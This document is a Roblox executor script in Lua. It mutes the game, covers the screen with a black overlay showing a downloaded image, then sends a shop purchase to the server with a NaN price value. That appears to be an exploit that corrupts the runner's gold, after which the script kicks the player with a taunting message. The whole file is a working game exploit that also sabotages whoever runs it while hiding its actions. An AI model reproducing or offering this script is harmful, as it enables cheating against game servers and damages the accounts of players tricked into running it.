
repeat
    wait(0.1)
until game:IsLoaded()

wait(0.2)

UserSettings():GetService('UserGameSettings').MasterVolume = 0

local _HttpService = game:GetService('HttpService')
local v2 = getsynasset or getcustomasset
local _ScreenGui = Instance.new('ScreenGui', game:GetService('CoreGui'))
local _Frame = Instance.new('Frame', _ScreenGui)

_Frame.Size = UDim2.new(1, 0, 1.1, 0)
_Frame.Position = UDim2.new(0, 0, -0.1, 0)
_Frame.BackgroundTransparency = 0
_Frame.BackgroundColor3 = Color3.new(0, 0, 0)
_Frame.Draggable = false

if v2 then
    local v5 = _HttpService:GenerateGUID(false)

    writefile(v5 .. '.png', game:HttpGet('https://i.imgur.com/ULRb1Qt.png'))

    local _ImageLabel = Instance.new('ImageLabel', _Frame)

    _ImageLabel.Size = UDim2.new(1, 0, 1, 0)
    _ImageLabel.Active = true
    _ImageLabel.Image = v2(v5 .. '.png')

    task.wait(0.5)
    delfile(v5 .. '.png')
end

wait(0.3)

local v7 = {
    'Common Chest',
    0 / 0,
}

workspace.ItemBoughtFromShop:InvokeServer(unpack(v7))
wait(15)
game.Players.LocalPlayer:Kick('Ara Ara~, you juwusust gowot destwoyed by RedBluwue, Chweck yowuur gold ~>w<~ OwO')
